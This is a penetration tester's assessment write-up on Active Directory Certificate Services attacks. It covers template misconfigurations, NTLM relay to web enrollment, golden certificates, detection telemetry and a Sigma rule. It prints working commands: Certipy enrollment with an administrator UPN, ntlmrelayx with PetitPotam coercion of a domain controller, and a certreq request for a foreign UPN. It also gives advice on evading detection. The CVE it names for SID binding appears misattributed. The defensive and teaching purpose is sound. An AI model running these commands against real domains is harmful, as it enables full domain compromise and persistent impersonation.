# ADCS security assessment: the forest lets a template decide who may assert an identity, and nobody treats that as a security decision

ADCS is not misconfigured by accident -- it is configured the way an attacker would configure it, because the people configuring it were told "make certificates work" and never told "certificates are domain-wide trust decisions." An 800-line GUI product bolted onto a template system inherited from Windows 2000 produces exactly one kind of estate: the path from authenticated user to Domain Admin runs through the certificate server, not through the domain controller. What follows works that surface at five layers: enrollment mechanics, enumeration discipline, the relay economy, the operator's decision path, and the persistence reality. The ESC taxonomy is vocabulary. The finding is always a trust decision someone made in 2009 and never revisited.

## ESC1 is an authorization bug wearing a crypto costume

The canonical finding is an enrollment template with `ENROLLEE_SUPPLIES_SUBJECT` (the `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` bit, 0x1, of the `msPKI-Certificate-Name-Flag` attribute) set, enrollment rights granted to Domain Users or Authenticated Users, and an EKU list containing Client Authentication (OID 1.3.6.1.5.5.7.3.2) or -- the jackpot -- the Any Purpose EKU (2.5.29.37.0) or no EKU constraint at all. The mechanism is trivial to state: the CA signs whatever subject the requester puts in the CSR, so I request a certificate with the UPN of a Domain Admin in the SAN, and PKINIT accepts the UPN from the cert because that is how smartcard logon works -- the certificate is the authentication factor, the subject is the identity claim:

```
certipy find -u jdoe@corp.local -p 'Summer2026!' -stdout
certipy req -u jdoe@corp.local -p 'Summer2026!' -ca CORP-CA \
  -template CorpUserAuth -upn administrator@corp.local
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.11
```

Now do the arithmetic on the exposure. A typical mid-size forest carries 40 to 200 template objects under `CN=Certificate Templates,CN=Public Key Services`, mostly children of the four default families that shipped with the product. Enumerating them all takes Certipy under two minutes on one LDAP connection. A finding costs three LDAP round trips and one PKCS#10 request -- a body around 1.5 to 2 KB -- and yields a PFX under 4 KB valid for the template's period, commonly one to two years. Compare the alternatives: cracking a 12-character random password at 94^12 (~4.7 x 10^23) candidates is not happening this decade at any GPU speed worth naming -- but the certificate path skips the entropy fight entirely. That asymmetry is the whole reason I start at the CA.

What deserves the analytical weight is not the flag but what its presence means: the organization decided that whoever chooses the subject name in the request is the person authorized to hold that identity. Reasonable for machine auto-enrollment, catastrophic for a template left open to Domain Users. Who revisits that enrollment decision ten years later? In practice, nobody. ESC1 through ESC8 are not eight bugs -- they are one taxonomy of "who is trusted to assert what, at which stage of enrollment": assertion of subject (ESC1), EKU applicability (ESC2, ESC3), enrollment-agent chains (ESC3), CA-level trust decisions (ESC5, ESC6, ESC7), and relay abuse across the protocol itself (ESC8). Memorize flags without the model and you will miss the CA flag that makes all of them irrelevant.

## Enumeration is where the engagement is won

Certipy, PSPKIAudit, `certutil -TInfo -v`, and the ADCSTemplate PowerShell module all get you data, but the discipline matters more than the tool. I maintain four inventories, and skipping any one has cost me findings. First, the CA objects in AD: `pKIEnrollmentService` objects under the Configuration partition's Enrollment Services container, `pKICertificateTemplate` objects, and the NTAuth store under `CN=NTAuthCertificates,CN=Public Key Services` that decides which CAs can authenticate principals at all. Second, template ACLs -- enrollment and autoenrollment rights, resolved transitively, because the group that matters is usually nested. Third, CA registry flags: `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6) turns every template into ESC1 regardless of its own settings, so assess the CA before the templates. Fourth, the HTTP surface: CertSrv and the CES/CSEP endpoints. The NTAuth point is underappreciated: an acquisition left a subsidiary's CA certificate in NTAuthSTORE years after the subsidiary was decommissioned -- unexploded ordnance with a five-year fuse, invisible to every template audit.

## ESC8 and the relay economy

Web Enrollment and CES over NTLM are the finding that turns ADCS from "privesc for people with a workstation" into "domain compromise from any host that can induce an NTLM authentication." The coercion family -- MS-RPRN printer change notifications, MS-EFSR `EfsRpcOpenFileRaw` (PetitPotam), MS-DFSNM -- gets a domain controller to authenticate NTLM to a URL you control; the ADCS HTTP endpoint accepts the relayed authentication and issues a certificate for the DC's machine account. A DC certificate via the `DomainController` template family, then PKINIT as the DC:

```
# from the listener: relay to the CA's web endpoint
ntlmrelayx.py -t https://CA01.corp.local/certsrv/certfnsh.asp \
  --adcs --template DomainController -smb2support
# coerce the DC at you
petitpotam.py -d corp.local LISTENER_IP DC01.corp.local
```

That cert yields a TGT for the DC, and from a DC certificate the remaining steps to DRSUAPI replication or a straight DA cert are bookkeeping. The cost side deserves real numbers. One successful coercion is a handful of SMB and RPC packets, and the relay leg is one NTLM exchange plus one HTTP POST to `certfnsh.asp` -- total wire footprint on the DC side well under 1 KB, and no more than two log lines depending on whether MS-EFSR auditing is on (it almost never is). If it succeeds, the detection surface is one event: a 4768 on the DC account with pre-auth type 15 from an IP that has never authenticated before. One event for a full domain compromise -- that is why ESC8 outranks any ESC1 in a hardened forest.

## The operator decision path: where the noise budget goes

Fork one: roast SPNs or enumerate the PKI first? The tempting option is roasting -- it is famous, it is one command. It is usually the wrong turn. Roasting fires a 4769 for every SPN you request and is among the best-signaled techniques in the enterprise; the PKI enumeration that might hand you the domain fires zero security events on most networks.

Fork two: you find an ESC1 template. The tempting option is to request a cert for `administrator@corp.local` immediately. Wrong turn, twice over. First, the UPN you claim shows up in the CA's issuance record and, if PKINIT succeeds, as a 4768 for the real Administrator -- you just announced the compromise from the identity everyone watches. Second, you have not confirmed the template's EKU actually supports smartcard logon; a template with `Encrypting File System` as its only application policy mints you a beautiful useless PFX. The right sequence: request a cert for a throwaway identity, run `certipy auth` against it, confirm the KDC accepts PKINIT from that template, and only then decide whether the Tier-0 escalation is worth the one event it costs. The rule I operate by: never let the first proof of a finding and the maximum impact of a finding be the same action.

## The mint monopoly: one model for the whole taxonomy

Here is the frame that organizes every ADCS finding better than the ESC numbering: the mint monopoly. In every forest there exists a set of principals who can mint assertions of identity, and the security of the domain is exactly the size and composition of that set. The set has layers -- the CA key itself (the absolute monopoly), the CA's registry flags (who can change the mint rules), template ACLs (who can use the mint), enrollment agents, and the relay surface. Every ESC class widens one layer: ESC1 widens who can use, ESC7 who can change the rules, ESC8 lets an unauthenticated coercer stand in a DC's place at the window. The model earns its keep two ways. For attack planning: each layer has a different cost, so you take the cheapest widening that reaches your target -- a template ACL that includes Domain Users is free; a CA-flag change is loud. For reporting: instead of "8 findings," the client gets one question -- who is in your mint monopoly, and did they choose to be? Remediation that does not shrink the set is motion, not security.

## Persistence: the golden certificate and the reset nobody has ever run

A certificate minted from a domain-authenticating template is a persistence primitive that outlives every password rotation in the forest. PKINIT logons show as 4768 with pre-auth type 15 rather than 2, and almost nobody alerts on unusual UPNs in cert-based TGT requests, because nobody has inventoried which UPNs are legitimate for cert logon. The endgame is the golden certificate: steal the CA's private key from the CA host (DPAPI-protected under the CA service account, recoverable as local admin), then forge certificates for any identity at will. The lifetime math: a ten-year forged cert covers roughly 87,600 hours of access, and the only true remediation is revoking the CA certificate and re-issuing the CA key -- the ADCS equivalent of the KRBTGT double reset -- and in twelve years I have not met a client who had ever run it. CRL discipline rarely saves you; most CAs publish on week-long intervals at best, so the window after your "revocation" is measured in days.

## A trust map, not a list of ESC numbers

| Layer | What I enumerate | Artifact of failure | Typical severity driver |
|---|---|---|---|
| CA objects | NTAuth store, CA registry flags, CRL config | stale acquired CA, EDITF flags | fleet-wide identity minting |
| Templates | name flags, EKUs, ACLs, schema version | ENROLLEE_SUPPLIES_SUBJECT + open enrollment | authenticated user to DA |
| Endpoints | CertSrv/CES bindings, auth providers | NTLM on `/certsrv/` | relay to DC cert |
| Host | CA private key protection, local admin | DPAPI-recoverable CA key | persistence past full reset |

Every line in the report converts to a named owner and a ticket: which principals can assert which identities through which issuance paths, and which survive the incident response the client actually plans to run. I have watched remediation programs fix ESC1 and leave the CA flags and NTAuth store untouched, then watched the same class of compromise recur within a year through the un-fixed paths. One telco back-office assessment still stings: every template scored clean, and the entire compromise path lived in one `EDITF_ATTRIBUTESUBJECTALTNAME2` flag on the CA itself -- set by a vendor during a 2018 PKI migration, visible only because I ran `certutil -getreg` on the CA host. Audit the decision, not the checkboxes.

## What the chain costs the attacker: opsec accounting

Rank the ADCS techniques by what they cost in noise, artifacts, and detection exposure, because the ranking decides engagement pacing. Enumeration of template and CA objects: near-zero cost, one or two 4662-class reads if object auditing is enabled -- free recon from a low-value foothold. Template enrollment of a throwaway identity: one CA issuance event (4886/4887), invisible unless CA auditing was switched on explicitly. ESC1 enrollment claiming a Tier-0 UPN: the subsequent PKINIT 4768 for a watched identity is the loudest single moment in the whole chain -- the step I defer, or skip by proving the path with a non-Tier-0 identity. Coercion plus relay (ESC8): loudest at the coercion leg, quiet at the relay leg. Golden-certificate key theft: the DPAPI decryption is offline and silent, but reaching local admin on the CA host means credential exposure on the most instrumented real estate in the estate. The pattern across all five: the moment of maximum impact is rarely the moment of maximum noise, and confusing the two burns you at exactly the wrong time.

## Failure modes: what it looks like when the chain breaks

Every step here has a characteristic failure, and the wrong recovery is more dangerous than the failure. Enumeration returns templates but no CAs: you are pointed at a GC whose partial replica omits the Configuration partition -- concluding "no ADCS exists" is the wrong recovery, and one client wrote exactly that in a 2019 internal report two weeks before an ESC6 finding. Enrollment returns `CERTSRV_E_TEMPLATE_DENIED`: your enrollment right arrives through a group you have not simulated -- resolve the rights as YOUR token; hammering variants is the wrong recovery, because five denials in the failed-request log look like a campaign. `certipy auth` fails with `KDC_ERR_CLIENT_NAME_MISMATCH`: the template EKU or UPN mapping did not survive -- do not assume PKINIT is blocked forest-wide. Relay fails with `STATUS_ACCESS_DENIED`: signing doing its job; do not brute-force coercion primitives. The right recovery at every failure is one controlled variation, then a decision. A request accepted, a cert issued, and PKINIT still refusing usually means an NTAuth store missing the CA -- itself reportable.

## What remains observable when the cert path works

Certificate attacks are quiet by design, so the telemetry has to be built deliberately. What I actually deploy: 4768 with pre-auth type 15 (PKINIT) baselined against a whitelist of legitimate cert-authenticating principals; Directory Service auditing on the template objects (Event 5136 on `pKICertificateTemplate` attribute changes); CertificationAuthority/Analytic on the CA for issuance requests with SANs; and SACLs on NTAuthCertificates for any modification. Certificate request auditing (the `AuditCertification` subcategory and 4886/4887-class issuance events) answers "who minted what," and its absence is itself the finding I write most often. Distinguish signal from noise early: autoenrollment machine renewals are constant and harmless -- expect a renewal wave roughly every 60 percent of the validity period; a user principal enrolling against a machine template, or any issuance where the SAN UPN differs from the requester's own identity, is the attack in motion and is nearly false-positive free.

| Signal | Event / field | Meaning | Noise |
|---|---|---|---|
| PKINIT 4768 from unexpected UPN | pre-auth type 15 | forged or stolen cert in use | very low |
| Template attribute write | 5136 on msPKI-Certificate-Name-Flag | ESC-class config change | low |
| CA issuance with SAN mismatch | 4886/4887 + request parser | mint monopoly widened | low |
| NTAuthCertificates modification | 5136 on NTAuth object | new mint authority anchored | none, always signal |
| Denied enrollment bursts | CA failed-request log | operator fumbling at the window | low |

The asymmetry that defines the defense: an attacker who can mint identity needs no malware, no beacon, and no stolen password -- the only thing standing between them and your forest is the enrollment configuration and whether you ever look at it. Fix the monopoly, then watch the window.

## The dialectic: the strongest defense, stated honestly

Steel-man the defense first. The strongest configuration I have seen in production: EEKU-constrained templates, managed SID binding tying the cert to the enrolling principal's SID (the CVE-2021-42321 fix rail), ESC8 closed by disabling NTLM on the CA endpoints with signing enforced on Web Enrollment and CES, Kerberos armoring making relay to PKINIT opaque, and CA auditing with failed requests logged. In that forest, ESC1 through ESC7 die at the template layer and ESC8 dies at the NTLM posture.

The bypass evolution is real. Against EKU constraints: a cert with only the Enroll EKU minted through an enrollment-agent chain (ESC3) still widens the mint monopoly without producing a 4768. Against the SID binding: certs enrolled through a legacy CA that never learned the extension are exempt, so the defense is only as wide as your youngest CA. Against NTLM disabled: coercion diversified -- MS-EFSR over multiple transports, MS-DFSNM, newer RPC paths. Against armoring: key-trust mapping still walks the UPN, and nobody inventories which UPNs may do cert logon. Where does the defense genuinely hold? Where the forest treats the CA as Tier-0, with change control on templates and a human who reads issuance anomalies weekly. It holds because someone owns the mint, not because the flags are right.

## End-to-end trace: one ESC1 request, hop by hop

Follow one artifact: a PFX minted for `administrator@corp.local` by a low-privileged workstation.

1. Discovery. LDAP reads the template via `(objectClass=pKICertificateTemplate)`. Transition: knowledge becomes an actionable template name.
2. Authorization. Certipy resolves the requester's groups against `ntSecurityDescriptor`. Transition: metadata becomes an authorization outcome -- granted, nothing logged.
3. CSR. A ~1.8 KB PKCS#10 request, SAN `administrator@corp.local`, throwaway key. Transition: intent becomes a protocol object.
4. Enrollment. POST to `certsrv/certfnsh.asp`. Transition: request becomes an issuance transaction -- event 4886 if auditing was ever on.
5. Issuance. `ENROLLEE_SUPPLIES_SUBJECT` set, the SAN passes unchallenged. Transition: identity claim becomes a cryptographic assertion.
6. PKINIT. The KDC maps the SAN UPN to Administrator, issues a TGT -- event 4768, pre-auth type 15. Transition: assertion becomes an authentication event, the loudest artifact in the chain.

## Actor tiers: the same template, three opponents

Script kiddie: runs Certipy against every template, claims `administrator@corp.local` immediately, lights up a 4768 on the most monitored identity within minutes of a foothold. Defenders see denied enrollment bursts, then one anomalous PKINIT 4768 -- the one signature with a playbook, which is why kiddie-tier ADCS gets caught.

Organized intrusion set: enumerates offline, requests a cert for a dormant-but-real service account, converts off-hours, never touches PKINIT from a host without prior authentication. The 4768 fires from an IP and time window matching the account's normal pattern -- telemetry exists and is priced to be ignorable.

Advanced actor: skips enrollment. They steal the CA key, harvest legitimate certificate stock, or forge a golden certificate outliving the engagement. No 4768 with type 15 at all if PKINIT is avoided for SChannel or S4U paths. 

## Detection engineering artifact: Sigma for the silent hops



```yaml
title: ADCS Issuance With SAN Subject Different From Requester
status: experimental
description: Certificate issued where the SAN UPN differs from the requesting principal.
logsource:
  product: windows
  service: certification_authority  # CA auditing must be enabled
detection:
  selection_issued:
    EventID: 4887
    RequestDisposition: '2'
  filter_self:
    RequesterName|contains: '$'   # machine self-enrollment renewals
  condition: selection_issued and not filter_self
falsepositives:
  - legitimate delegated issuance (enrollment agents, DCOM CEP)
level: high
```

False-positive budget: healthy autoenrollment produces tens of thousands of 4887 events per validity cycle, but renewals are self-matches, so the filter removes the bulk. What remains is delegated issuance -- 5 to 40 events per week per CA, all attributable to named service accounts. The cost you cannot waive: the rule requires CA auditing most CAs ship with off.

## What I would hunt next

NTAuth store archaeology: every forest I audit holds a CA certificate from a decommissioned subsidiary or acquisition, and it can still mint forest-trusting assertions if the key ever leaked. Variant-hunt the SID binding extension: which CAs silently omit it, making the CVE-2021-42321 fix a patchwork? Then the enrollment-agent economy: ESC3 chains whose transitive closure of who-can-mint-for-whom has never been computed. The mint monopoly has more windows than the taxonomy names; hunt the unnamed ones.

## Proof of concept

`v5-poc/adcs-security-assessment-poc.ps1` builds the exact ESC1 certreq payload -- an .inf requesting a foreign UPN SAN -- and optionally submits it to the lab CA.

```
[Extensions]
2.5.29.17 = "{text}"
_continue_ = "upn=$San&"

[RequestAttributes]
CertificateTemplate = $Template
"@

certreq -new "$reqPath.inf" $reqPath
certreq -submit -config "$Ca" $reqPath $cerPath
```

On the lab CA the reply is `0x0 -- Issued` and `certutil -dump` shows the requester CN next to the foreign UPN; against the stock User template certreq refuses.

## The lab

`v5-lab/adcs-security-assessment-lab.yml`: a 25-minute VM recipe for a lab DC plus AD CS with a duplicated supply-in-request template.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
